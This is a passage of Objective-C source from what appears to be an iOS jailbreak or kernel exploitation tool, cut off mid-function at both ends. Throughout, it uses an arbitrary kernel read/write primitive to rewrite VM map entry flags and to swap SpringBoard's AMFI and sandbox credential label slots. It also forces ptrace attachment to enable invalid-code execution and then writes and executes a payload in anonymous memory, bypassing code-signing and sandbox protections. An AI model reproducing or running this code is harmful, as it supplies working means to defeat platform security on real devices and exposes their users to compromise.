    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMAP result addr=0x%llx cur=0x%x max=0x%x",
        (unsigned long long)targetAddr, curProt, maxProt]);
    uint32_t flags = 0;
    uint64_t entry = 0;
    uint32_t scanned = 0;
    BOOL found = targetAddr && EPFindEntry(kernel, map, targetAddr, &entry,
                                           &flags, &scanned);
    uint32_t postFlags = flags;
    BOOL patched = NO;
    BOOL protectCalled = NO;
    uint32_t protectRet = 0xffffffffu;
    if (found) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPREMAP entry=0x%llx scanned=%u %@",
            (unsigned long long)entry, scanned, EPDescribeFlags(flags)]);
        if (epAdhocSource) {
            uint32_t rp = (flags & EPFlagProtMask) >> EPFlagProtShift;
            BOOL assocOK = remapOK && remapCode == 0 &&
                (flags & EPFlagCSMAssociated) &&
                (rp & VM_PROT_EXECUTE);
            if (!assocOK) {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPADHOC remap association failed: remapRet=0x%x flags=0x%x prot=0x%x csm=%d; abort before call",
                    remapCode, flags, rp,
                    (flags & EPFlagCSMAssociated) ? 1 : 0]);
                if (error) *error = EPError(59, @"ad-hoc remap association failed");
                return NO;
            }
        }
        uint32_t oldF = 0, newF = 0;
        if (epAnonDebug) {
            uint64_t oldWord = 0;
            (void)EPRead(kernel, entry + EPEntryFlagsOffset, &oldWord, 8);
            oldF = (uint32_t)oldWord;
            newF = (oldF & ~(uint32_t)(EPFlagProtMask |
                                        EPFlagMaxProtMask)) |
                (5u << EPFlagProtShift) | (7u << EPFlagMaxProtShift) |
                EPFlagCSMAssociated | EPFlagResilientCodesign |
                EPFlagXNUUserDebug;
            uint64_t newWord = (oldWord & 0xffffffff00000000ULL) |
                (uint64_t)newF;
            BOOL wrote = (newWord == oldWord);
            if (!wrote) {
                if (newWord > oldWord) {
                    wrote = [kernel kmax64:entry + EPEntryFlagsOffset
                                     value:newWord];
                } else {
                    wrote = [kernel write64:entry + EPEntryFlagsOffset
                                      value:newWord observed:NO];
                }
            }
            patched = wrote;
        } else {
            patched = EPPatchEntryFlags(kernel, entry, &oldF, &newF);
        }
        uint64_t back = 0;
        (void)EPRead(kernel, entry + EPEntryFlagsOffset, &back, 8);
        postFlags = (uint32_t)(back & 0xffffffffULL);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPREMAP patch entry=0x%llx ok=%d old=0x%x new=0x%x back=0x%x %@",
            (unsigned long long)entry, patched, oldF, newF, postFlags,
            EPDescribeFlags(postFlags)]);
        if (!epAnonDebug && patched && remapOK && remapCode == 0) {
            uint64_t protArgs[8] = {(uint64_t)sbTaskPort, targetAddr,
                mapSize, 0, VM_PROT_READ | VM_PROT_EXECUTE, 0, 0, 0};
            uint64_t protRet = ~0ULL;
            NSError *protErr = nil;
            EPMsgbuf mbProt = EPMsgbufSnapshot(kernel);
            BOOL protOK = krw_duo_general_call_name("mach_vm_protect",
                protArgs, &protRet, &protErr);
            EPLogMsgbufDelta(kernel, mbProt, @"EPREMAP_PROT");
            protectCalled = YES;
            protectRet = protOK ? (uint32_t)protRet : 0xffffffffu;
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPREMAP mach_vm_protect ok=%d ret=0x%x err=%@",
                protOK, (unsigned)protectRet,
                protErr.localizedDescription ?: @"none"]);
            uint64_t back2 = 0;
            if (EPRead(kernel, entry + EPEntryFlagsOffset, &back2, 8))
                postFlags = (uint32_t)(back2 & 0xffffffffULL);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPREMAP post-protect entry=0x%llx %@",
                (unsigned long long)entry, EPDescribeFlags(postFlags)]);
        }
    } else if (targetAddr) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPREMAP entry lookup failed scanned=%u", scanned]);
    }
    uint32_t prot = (postFlags & EPFlagProtMask) >> EPFlagProtShift;
    BOOL mappedExec = remapOK && remapCode == 0 && targetAddr && found &&
        (postFlags & EPFlagCSMAssociated) && (prot & VM_PROT_EXECUTE) &&
        (!protectCalled || protectRet == 0);
    /* VM-validation exec probe: remap shares the signed dylib's vnode
     * vm_object. Patch only protection/maxprot on the marker's entry, keep
     * csm_associated/rcs/xnu_user_debug clear, then call it. vm_fault will
     * hash-validate the page against the code signature blob and map it as
     * XNU_USER_EXEC (no TXM debug-region / allowsInvalidCode required). */
    if (remapOK && remapCode == 0 && targetAddr && funcOff < mapSize) {
        uint64_t mAddr = targetAddr + funcOff;
        uint64_t mEntry = 0;
        uint32_t mFlags = 0, mScan = 0;
        BOOL mFound = EPFindEntry(kernel, map, mAddr, &mEntry, &mFlags,
                                  &mScan);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPVMEXEC entry found=%d entry=0x%llx scanned=%u flags=0x%08x",
            mFound, (unsigned long long)mEntry, mScan, mFlags]);
        if (mFound) {
            uint64_t oldWord = 0;
            (void)EPRead(kernel, mEntry + EPEntryFlagsOffset, &oldWord, 8);
            uint32_t oldF = (uint32_t)oldWord;
            uint32_t newF = oldF;
            newF = (newF & ~(uint32_t)(EPFlagProtMask | EPFlagMaxProtMask)) |
                (5u << EPFlagProtShift) | (7u << EPFlagMaxProtShift);
            if (!epAnonDebug) {
                newF &= ~(uint32_t)(EPFlagResilientCodesign |
                    EPFlagXNUUserDebug);
                if (!epAdhocSource) {
                    newF &= ~(uint32_t)EPFlagCSMAssociated;
                }
            }
            uint64_t newWord = (oldWord & 0xffffffff00000000ULL) |
                (uint64_t)newF;
            BOOL wrote = NO;
            if (newWord != oldWord) {
                if (newWord > oldWord) {
                    wrote = [kernel kmax64:mEntry + EPEntryFlagsOffset
                                      value:newWord];
                } else {
                    wrote = [kernel write64:mEntry + EPEntryFlagsOffset
                                       value:newWord observed:NO];
                }
            } else {
                wrote = YES;
            }
            uint64_t backWord = 0;
            (void)EPRead(kernel, mEntry + EPEntryFlagsOffset, &backWord, 8);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPVMEXEC patch entry=0x%llx adhoc=%d anon=%d old=0x%x new=0x%x wrote=%d back=0x%x %@",
                (unsigned long long)mEntry, epAdhocSource, epAnonDebug,
                oldF, newF, wrote, (uint32_t)backWord,
                EPDescribeFlags((uint32_t)backWord)]);
            uint64_t vmRet = 0;
            NSError *vmErr = nil;
            EPMsgbuf mbVm = EPMsgbufSnapshot(kernel);
            BOOL vmCallOK = krw_duo_general_call_address(mAddr, NULL,
                                                         &vmRet, &vmErr);
            EPLogMsgbufDelta(kernel, mbVm, @"EPVMEXEC_CALL");
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPVMEXEC call addr=0x%llx callOK=%d ret=0x%llx err=%@",
                (unsigned long long)mAddr, vmCallOK,
                (unsigned long long)vmRet,
                vmErr.localizedDescription ?: @"none"]);
            uint32_t wantRet = epAnonDebug ? 0x1337u : 0x5151u;
            if (vmCallOK && (uint32_t)vmRet == wantRet) {
                if (summary) *summary = [NSString stringWithFormat:
                    @"vmexec marker=0x%llx addr=0x%llx entry=0x%llx flags=0x%08x anon=%d",
                    (unsigned long long)vmRet, (unsigned long long)mAddr,
                    (unsigned long long)mEntry, (uint32_t)backWord,
                    epAnonDebug];
                return YES;
            }
        }
    }
    if (epAnonDebug) {
        if (error) *error = EPError(67, @"anon debug remap exec failed");
        return NO;
    }
    TCTweakCoreWatcherLog(@"EPREMAP starting EPBYPASS (cred label AMFI/sandbox swap + ptrace PT_TRACE_ME)");
    uint64_t markerRet = 0;
    BOOL markerOK = NO;
    {
        TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
        TCProcessInfo *sbInfo = [TCProcess.shared processNamed:@"SpringBoard"];
        uint64_t selfProc = selfInfo.procAddress;
        uint64_t sbProc = sbInfo.procAddress;
        uint64_t selfLab = EPBypassCredLabel(kernel, selfProc);
        uint64_t sbLab = EPBypassCredLabel(kernel, sbProc);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPBYPASS procs self=0x%llx sb=0x%llx labs self=0x%llx sb=0x%llx",
            (unsigned long long)selfProc, (unsigned long long)sbProc,
            (unsigned long long)selfLab, (unsigned long long)sbLab]);
        if (!EPIsKernelPointer(selfLab) || !EPIsKernelPointer(sbLab)) {
            TCTweakCoreWatcherLog(@"EPBYPASS cred label unavailable");
        } else {
            uint64_t selfSlot0 = 0, sbSlot0 = 0, sbSlot1 = 0;
            (void)EPRead(kernel, selfLab + 8, &selfSlot0, 8);
            (void)EPRead(kernel, sbLab + 8, &sbSlot0, 8);
            (void)EPRead(kernel, sbLab + 16, &sbSlot1, 8);
            /* Pick a candidate process whose sandbox profile allows
             * system-debug (mask bit26 set or NULL mask). */
            uint64_t candSlot1 = 0;
            NSString *candName = @"none";
            NSArray<TCProcessInfo *> *cands =
                EPCollectAllMaskTracerCandidates(kernel);
            for (TCProcessInfo *ci in cands) {
                if (ci.pid <= 1 || ci.pid == getpid() || ci.pid == 37) continue;
                uint64_t cl = EPBypassCredLabel(kernel, ci.procAddress);
                if (!EPIsKernelPointer(cl)) continue;
                uint64_t s1 = 0;
                if (!EPRead(kernel, cl + 16, &s1, 8)) continue;
                s1 = EPNormalizePointer(s1);
                if (!EPIsKernelPointer(s1)) continue;
                candSlot1 = s1;
                candName = ci.name ?: @"?";
                break;
            }
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPBYPASS slots selfSlot0=0x%llx sbSlot0=0x%llx sbSlot1=0x%llx "
                @"cand=%@ candSlot1=0x%llx",
                (unsigned long long)selfSlot0, (unsigned long long)sbSlot0,
                (unsigned long long)sbSlot1, candName,
                (unsigned long long)candSlot1]);
            uint64_t pte0 = 0, pte1 = 0;
            BOOL ok0 = EPKernelLeafInfo(kernel, sbLab + 8, &pte0);
            BOOL ok1 = EPKernelLeafInfo(kernel, sbLab + 16, &pte1);
            BOOL w0 = ok0 && (((pte0 >> 7) & 1) == 0);
            BOOL w1 = ok1 && (((pte1 >> 7) & 1) == 0);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPBYPASS pte slot0=0x%llx ok0=%d w0=%d slot1=0x%llx ok1=%d w1=%d",
                (unsigned long long)pte0, ok0, w0,
                (unsigned long long)pte1, ok1, w1]);
            BOOL swapped0 = NO, swapped1 = NO;
            if (w0 && selfSlot0) {
                BOOL wr = [kernel writeBuffer:sbLab + 8 input:&selfSlot0 size:8];
                uint64_t back = 0;
                (void)EPRead(kernel, sbLab + 8, &back, 8);
                swapped0 = wr && back == selfSlot0;
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPBYPASS swap slot0 wrote=%d back=0x%llx ok=%d",
                    wr, (unsigned long long)back, swapped0]);
            }
            if (w1 && candSlot1) {
                BOOL wr = [kernel writeBuffer:sbLab + 16 input:&candSlot1 size:8];
                uint64_t back = 0;
                (void)EPRead(kernel, sbLab + 16, &back, 8);
                swapped1 = wr && back == candSlot1;
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPBYPASS swap slot1 wrote=%d back=0x%llx ok=%d",
                    wr, (unsigned long long)back, swapped1]);
            }
            /* Run ptrace(PT_TRACE_ME) inside SpringBoard through Duo. */
            uint64_t ptraceArgs[8] = {0, 0, 0, 0, 0, 0, 0, 0};
            uint64_t ptraceRet = ~0ULL;
            NSError *ptraceErr = nil;
            EPMsgbuf mbPt = EPMsgbufSnapshot(kernel);
            BOOL ptraceCallOK = krw_duo_general_call_name("ptrace",
                ptraceArgs, &ptraceRet, &ptraceErr);
            EPLogMsgbufDelta(kernel, mbPt, @"EPBYPASS_PTRACE");
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPBYPASS ptrace TRACE_ME callOK=%d ret=0x%llx err=%@",
                ptraceCallOK, (unsigned long long)ptraceRet,
                ptraceErr.localizedDescription ?: @"none"]);
            uint64_t allowsNow = 0;
            BOOL allowsOK = EPReadProcTXMAllows(kernel, sbProc, &allowsNow);
            uint32_t lf = [kernel read32OrZero:sbProc + 0x448];
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPBYPASS after ptrace txm=0x%llx allowsOK=%d allows=0x%llx "
                @"bit0=%llu sbLflag=0x%x",
                (unsigned long long)sbProc, allowsOK,
                (unsigned long long)allowsNow,
                (unsigned long long)(allowsNow & 1), lf]);
            if (swapped1) {
                (void)[kernel writeBuffer:sbLab + 16 input:&sbSlot1 size:8];
                uint64_t back = 0;
                (void)EPRead(kernel, sbLab + 16, &back, 8);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPBYPASS restore slot1 back=0x%llx ok=%d",
                    (unsigned long long)back, back == sbSlot1]);
            }
            if (swapped0) {
                (void)[kernel writeBuffer:sbLab + 8 input:&sbSlot0 size:8];
                uint64_t back = 0;
                (void)EPRead(kernel, sbLab + 8, &back, 8);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPBYPASS restore slot0 back=0x%llx ok=%d",
                    (unsigned long long)back, back == sbSlot0]);
            }
            if (allowsOK && (allowsNow & 1)) {
                /* Clear P_LTRACED/P_LSIGEXC set by PT_TRACE_ME. */
                uint32_t fixed = lf & ~(0x400u | 0x800u);
                if (fixed != lf) {
                    (void)[kernel writeBuffer:sbProc + 0x448
                                         input:&fixed size:4];
                }
                /* EPANON: anonymous page + mach_vm_protect RX + call. */
                NSError *ae = nil;
                uint64_t mmapArgs[8] = {0, 0x4000, 3 /* RW */,
                    0x1002 /* PRIVATE|ANON */, (uint64_t)-1, 0, 0, 0};
                uint64_t mapAddr = 0;
                BOOL mapOK = krw_duo_general_call_name("mmap", mmapArgs,
                                                       &mapAddr, &ae);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPANON mmap ok=%d addr=0x%llx err=%@", mapOK,
                    (unsigned long long)mapAddr,
                    ae.localizedDescription ?: @"none"]);
                if (mapOK && mapAddr && mapAddr <= 0x00007fffffffffffULL) {
                    EPMsgbuf mbW = EPMsgbufSnapshot(kernel);
                    BOOL wrote = krw_duo_general_write(mapAddr, kEPPayload,
                                                       sizeof(kEPPayload), &ae);
                    EPLogMsgbufDelta(kernel, mbW, @"EPANON_WRITE");
                    uint8_t rd[8] = {0};
                    NSError *re = nil;
                    BOOL rdOK = krw_duo_general_read(mapAddr, rd, 8, &re);
                    uint64_t rdb = 0;
                    memcpy(&rdb, rd, 8);
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"EPANON wrote=%d readOK=%d back=0x%016llx err=%@",
                        wrote, rdOK, (unsigned long long)rdb,
                        ae.localizedDescription ?: @"none"]);
                    if (wrote) {
                        uint64_t protArgs[8] = {(uint64_t)sbTaskPort, mapAddr,
                            0x4000, 0, VM_PROT_READ | VM_PROT_EXECUTE,
                            0, 0, 0};
                        uint64_t pRet = ~0ULL;
                        NSError *pe = nil;
                        EPMsgbuf mbP = EPMsgbufSnapshot(kernel);
                        BOOL pOK = krw_duo_general_call_name("mach_vm_protect",
                            protArgs, &pRet, &pe);
                        EPLogMsgbufDelta(kernel, mbP, @"EPANON_PROT");
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"EPANON protect ok=%d ret=0x%x err=%@",
                            pOK, (uint32_t)pRet,
                            pe.localizedDescription ?: @"none"]);
                        uint64_t aentry = 0;
                        uint32_t aflags = 0, ascan = 0;
                        BOOL afound = EPFindEntry(kernel, map, mapAddr,
                                                  &aentry, &aflags, &ascan);
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"EPANON entry found=%d entry=0x%llx scanned=%u %@",
                            afound, (unsigned long long)aentry, ascan,
                            EPDescribeFlags(aflags)]);
                        uint32_t aprot =
                            (aflags & EPFlagProtMask) >> EPFlagProtShift;
                        BOOL execReady = pOK && (uint32_t)pRet == 0 && afound &&
                            (aflags & EPFlagXNUUserDebug) &&
                            (aprot & VM_PROT_EXECUTE);
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"EPANON execReady=%d", execReady]);
                        if (execReady) {
                            uint64_t ares = 0;
                            NSError *ce = nil;
                            BOOL cOK = krw_duo_general_call_address(mapAddr,
                                    NULL, &ares, &ce);
                            TCTweakCoreWatcherLog([NSString stringWithFormat:
                                @"EPANON call ok=%d result=0x%llx err=%@",
                                cOK, (unsigned long long)ares,
                                ce.localizedDescription ?: @"none"]);
                            if (cOK && (uint32_t)ares == 0x1337u) {
                                markerOK = YES;
                                markerRet = ares;
                                entry = aentry;
                                flags = aflags;
                                targetAddr = mapAddr;
                            }
                        }
                    }
                }
            }
        }
    }
    {
        uint64_t freeArgs[8] = {scratch, 0, 0, 0, 0, 0, 0, 0};
        uint64_t fr = 0;
        NSError *fe = nil;
        (void)krw_duo_general_call_name("free", freeArgs, &fr, &fe);
    }
    if (markerOK) {
        if (summary) *summary = [NSString stringWithFormat:
            @"remap=0x%llx entry=0x%llx flags=0x%08x marker=0x%llx",
            (unsigned long long)targetAddr, (unsigned long long)entry, flags,
            (unsigned long long)markerRet];
        return YES;
    }
    if (error) *error = EPError(48, [NSString stringWithFormat:
        @"remap probe failed callOK=%d ret=0x%x addr=0x%llx cur=0x%x flags=0x%08x",
        remapOK, remapCode, (unsigned long long)targetAddr, curProt, flags]);
    return NO;
}

BOOL TCExecProbeRemote(uint64_t targetProcAddress, pid_t attachPid,
                       NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(20, @"KRW is not ready");
        return NO;
    }
    BOOL fromProcRO = NO;
    uint64_t task = EPTaskForProc(kernel, targetProcAddress, &fromProcRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    if (!task || !map) {
        if (error) *error = EPError(21, [NSString stringWithFormat:
            @"target task/map unavailable task=0x%llx map=0x%llx",
            (unsigned long long)task, (unsigned long long)map]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE proc=0x%llx task=0x%llx(via=%@) map=0x%llx",
        (unsigned long long)targetProcAddress, (unsigned long long)task,
        fromProcRO ? @"proc_ro" : @"proc_task", (unsigned long long)map]);

    uint64_t mmapArgs[8] = {0, 0x4000, PROT_READ | PROT_WRITE,
        MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0, 0, 0};
    uint64_t va = 0;
    NSError *callError = nil;
    if (!krw_duo_general_call_name("mmap", mmapArgs, &va, &callError)) {
        if (error) *error = callError ?: EPError(22, @"target mmap failed");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE mmap=0x%llx", (unsigned long long)va]);
    if (!va || va == ~0ULL) {
        if (error) *error = EPError(23, [NSString stringWithFormat:
            @"target mmap returned 0x%llx", (unsigned long long)va]);
        return NO;
    }

    /* Resolve the target pmap's TXM address space (pmap->txm_addr_space at
     * +0x88). The stored pointer is PAC-signed; valid kernel VAs are 47-bit
     * sign-extended (bits 46:0), which covers the 0xfffffd... TXM region. */
    uint64_t pmapRaw = 0, pmap = 0, txmRaw = 0, txm = 0;
    if (EPRead(kernel, map + 0x58, &pmapRaw, sizeof(pmapRaw))) {
        pmap = EPNormalizePointer(pmapRaw);
    }
    if (pmap && EPRead(kernel, pmap + 0x88, &txmRaw, sizeof(txmRaw))) {
        txm = EPNormalizePointer(txmRaw);
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE pmapRaw=0x%llx pmap=0x%llx txmRaw=0x%llx txm=0x%llx",
        (unsigned long long)pmapRaw, (unsigned long long)pmap,
        (unsigned long long)txmRaw, (unsigned long long)txm]);
    if (txm < 0xffff800000000000ULL || txm == ~0ULL) {
        if (error) *error = EPError(30, @"could not resolve target TXM space");
        return NO;
    }

    uint64_t txmWords[14] = {0};
    BOOL txmWordsOK = EPRead(kernel, txm, txmWords, sizeof(txmWords));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE txm dump ok=%d", txmWordsOK]);
    for (int i = 0; i < 14; ++i) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE txm[+0x%02x]=0x%016llx", i * 8,
            (unsigned long long)txmWords[i]]);
    }
    if (!txmWordsOK) {
        if (error) *error = EPError(31, @"TXM address space is unreadable");
        return NO;
    }

    uint64_t allowsWord = 0;
    if (!EPRead(kernel, txm + 0x30, &allowsWord, sizeof(allowsWord))) {
        if (error) *error = EPError(32, @"TXM allowsInvalidCode unreadable");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE txm allows=0x%llx bit0=%llu",
        (unsigned long long)allowsWord,
        (unsigned long long)(allowsWord & 1)]);
    if ((allowsWord & 1) == 0) {
        /* SpringBoard uses the protobox SpringBoard profile, which allows
         * system-debug; launchd's platform profile denies it for initproc, so
         * PT_TRACE_ME from us could never pass Sandbox. Have SpringBoard
         * call ptrace(PT_ATTACHEXC, our pid): AMFI allows because our process
         * has get-task-allow in developer mode, and cs_allow_invalid() runs
         * on us (TXM selector 0x29 -> allowsInvalidCode) and on SpringBoard.
         * P_LPPWAIT armed on our proc keeps the resulting SIGSTOP pending but
         * filtered in issignal_locked(). */
        EPRemoteTrySandboxInit(va);
        TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
        BOOL lpOK = selfInfo.procAddress ?
            EPEnsureLPPWait(kernel, selfInfo.procAddress) : NO;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE lflag P_LPPWAIT=%d self=0x%llx attachPid=%d",
            lpOK, (unsigned long long)(selfInfo.procAddress ?: 0),
            (int)attachPid]);
        if (!lpOK || attachPid <= 1) {
            if (error) *error = EPError(33, @"could not arm P_LPPWAIT for attach");
            return NO;
        }
        EPMsgbuf mbPre = EPMsgbufSnapshot(kernel);
        uint64_t ptraceArgs[8] = {14 /* PT_ATTACHEXC */,
            (uint64_t)(uint32_t)attachPid, 0, 0, 0, 0, 0, 0};
        uint64_t ptraceRet = ~0ULL;
        NSError *ptraceError = nil;
        BOOL ptraceOK = krw_duo_general_call_name("ptrace", ptraceArgs,
                                                  &ptraceRet, &ptraceError);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE ptrace(PT_ATTACHEXC, %d) ok=%d ret=0x%llx err=%@",
            (int)attachPid, ptraceOK, (unsigned long long)ptraceRet,
            ptraceError.localizedDescription ?: @"none"]);
        {
            /* Capture exactly what the kernel wrote to msgbuf during the
             * ptrace call (AMFI denial logs there when logflag is set). */
            EPMsgbuf mbPost = EPMsgbufSnapshot(kernel);
            uint32_t delta = 0;
            if (mbPre.ok && mbPost.ok && mbPre.size == mbPost.size &&
                mbPre.size > 0) {
                delta = (mbPost.bufx + mbPost.size - mbPre.bufx) %
                        mbPost.size;
            }
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE msgbuf delta preOk=%d x=%u postOk=%d x=%u size=%u delta=%u",
                mbPre.ok, mbPre.bufx, mbPost.ok, mbPost.bufx,
                mbPost.size, delta]);
            if (delta > 0 && delta <= mbPost.size) {
                uint32_t want = delta > 8192 ? 8192 : delta;
                uint32_t start = (mbPost.bufx + mbPost.size - want) %
                                 mbPost.size;
                uint8_t *chunk = (uint8_t *)malloc(want);
                if (chunk) {
                    if (EPMsgbufReadRing(kernel, &mbPost, start, want,
                                         chunk)) {
                        BOOL sawAMFI = EPMemContains(chunk, want, "AMFI:");
                        BOOL sawTFP = EPMemContains(chunk, want,
                                                    "task_for_pid");
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"TCVMPROBE REMOTE msgbuf delta start=%u want=%u sawAMFI=%d sawTFP=%d",
                            start, want, sawAMFI, sawTFP]);
                        NSMutableString *text =
                            [NSMutableString string];
                        for (uint32_t k = 0; k < want; ++k) {
                            unsigned char c = chunk[k];
                            if (c == '\n') c = '|';
                            else if (c == '\r' || c == '\t') c = ' ';
                            if (c >= 32 && c < 127)
                                [text appendFormat:@"%c", c];
                            else
                                [text appendString:@"."];
                        }
                        for (NSUInteger pos = 0;
                             pos < text.length; pos += 700) {
                            NSUInteger len = MIN((NSUInteger)700,
                                text.length - pos);
                            TCTweakCoreWatcherLog([NSString stringWithFormat:
                                @"TCVMPROBE REMOTE msgbuf text[%lu+%lu]: %@",
                                (unsigned long)pos, (unsigned long)len,
                                [text substringWithRange:
                                    NSMakeRange(pos, len)]]);
                        }
                    } else {
                        TCTweakCoreWatcherLog(
                            @"TCVMPROBE REMOTE msgbuf delta read failed");
                    }
                    free(chunk);
                }
            }
        }
        {
            uint64_t zeroArgs[8] = {0};
            uint64_t errnoPtr = 0;
            NSError *errnoError = nil;
            BOOL errnoCallOK = krw_duo_general_call_name("__error", zeroArgs,
                                                         &errnoPtr,
                                                         &errnoError);
            int32_t remoteErrno = -999;
            BOOL errnoReadOK = NO;
            if (errnoCallOK && errnoPtr) {
                errnoReadOK = krw_duo_general_read(errnoPtr, &remoteErrno,
                                                   sizeof(remoteErrno),
                                                   &errnoError);
            }
            uint64_t remoteUid = ~0ULL;
            NSError *uidError = nil;
            BOOL uidOK = krw_duo_general_call_name("getuid", zeroArgs,
                                                   &remoteUid, &uidError);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE ptrace errno callOK=%d ptr=0x%llx readOK=%d errno=%d uidOK=%d targetUid=%llu localUid=%u err=%@",
                errnoCallOK, (unsigned long long)errnoPtr, errnoReadOK,
                remoteErrno, uidOK, (unsigned long long)remoteUid,
                (unsigned)getuid(),
                errnoError.localizedDescription ?: @"none"]);
        }
        {
            TCProcessInfo *sbNow =
                [TCProcess.shared processNamed:@"SpringBoard"];
            uint32_t sf = 0, slf = 0;
            if (sbNow.procAddress) {
                sf = [kernel read32OrZero:sbNow.procAddress + 0x444];
                slf = [kernel read32OrZero:sbNow.procAddress + 0x448];
            }
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE SpringBoard proc=0x%llx pflag=0x%x lflag=0x%x (traced=%u lnoattach=%u lppwait=%u)",
                (unsigned long long)(sbNow.procAddress ?: 0), sf, slf,
                (slf & 0x400) ? 1 : 0, (slf & 0x1000) ? 1 : 0,
                (slf & 0x2000) ? 1 : 0]);
        }
        if (gEPLFlagOffset && selfInfo.procAddress) {
            uint32_t lf = [kernel read32OrZero:
                selfInfo.procAddress + gEPLFlagOffset];
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE self lflag after attach attempt=0x%x (traced=%u sigexc=%u lppwait=%u)",
                lf, (lf & EP_P_LTRACED) ? 1 : 0,
                (lf & EP_P_LSIGEXC) ? 1 : 0,
                (lf & EP_P_LPPWAIT) ? 1 : 0]);
        }
        usleep(50000);
        uint64_t afterWord = 0;
        BOOL afterOK = EPRead(kernel, txm + 0x30, &afterWord,
                              sizeof(afterWord));
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE txm afterOK=%d after=0x%llx bit0=%llu",
            afterOK, (unsigned long long)afterWord,
            (unsigned long long)(afterWord & 1)]);
        BOOL selfFromRO = NO;
        uint64_t selfTask = selfInfo.procAddress ?
            EPTaskForProc(kernel, selfInfo.procAddress, &selfFromRO) : 0;
        uint64_t selfMap = selfTask ? EPMapForTask(kernel, selfTask) : 0;
        uint64_t selfPmapRaw = 0, selfPmap = 0, selfTxmRaw = 0, selfTxm = 0;
        if (selfMap && EPRead(kernel, selfMap + 0x58, &selfPmapRaw, 8))
            selfPmap = EPNormalizePointer(selfPmapRaw);
        if (selfPmap && EPRead(kernel, selfPmap + 0x88, &selfTxmRaw, 8))
            selfTxm = EPNormalizePointer(selfTxmRaw);
        uint64_t selfAllows = 0;
        BOOL selfOK = selfTxm &&
            EPRead(kernel, selfTxm + 0x30, &selfAllows, 8);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE self txm=0x%llx ok=%d allows=0x%llx bit0=%llu",
            (unsigned long long)selfTxm, selfOK,
            (unsigned long long)selfAllows,
            (unsigned long long)(selfAllows & 1)]);
        if (!afterOK || (afterWord & 1) == 0) {
            if (error) *error = EPError(33, [NSString stringWithFormat:
                @"PT_ATTACHEXC done but target TXM allowsInvalidCode not set "
                @"(ptraceRet=0x%llx target=0x%llx self=0x%llx)",
                (unsigned long long)ptraceRet,
                (unsigned long long)afterWord,
                (unsigned long long)selfAllows]);
            return NO;
        }
        allowsWord = afterWord;
    }

    /* Fault the page in as a plain anonymous RW page first. */
    callError = nil;
    if (!krw_duo_general_write(va, kEPPayload, sizeof(kEPPayload),
                               &callError)) {
        if (error) *error = callError ?: EPError(26, @"target payload write failed");
        return NO;
    }
    uint8_t readback[8] = {0};
    NSError *rbError = nil;
    BOOL rbOK = krw_duo_general_read(va, readback, sizeof(readback), &rbError);
    uint64_t rbBytes = 0;
    memcpy(&rbBytes, readback, sizeof(rbBytes));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE payload written 0x%016llx readback_ok=%d bytes=0x%016llx",
        (unsigned long long)va, rbOK, (unsigned long long)rbBytes]);

    /* Prefer the Mach trap (no MAC mprotect hook). Fall back to mprotect. */
    kern_return_t kr = KERN_FAILURE;
    BOOL haveMachResult = NO;
    uint64_t taskPort = 0;
    BOOL haveTaskPort = NO;
    uint64_t selfSymAddr = (uint64_t)(uintptr_t)
        dlsym(RTLD_DEFAULT, "mach_task_self_");
    if (selfSymAddr) {
        NSError *readError = nil;
        if (krw_duo_general_read(selfSymAddr, &taskPort, sizeof(uint32_t),
                                 &readError) && taskPort) {
            haveTaskPort = YES;
        } else {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
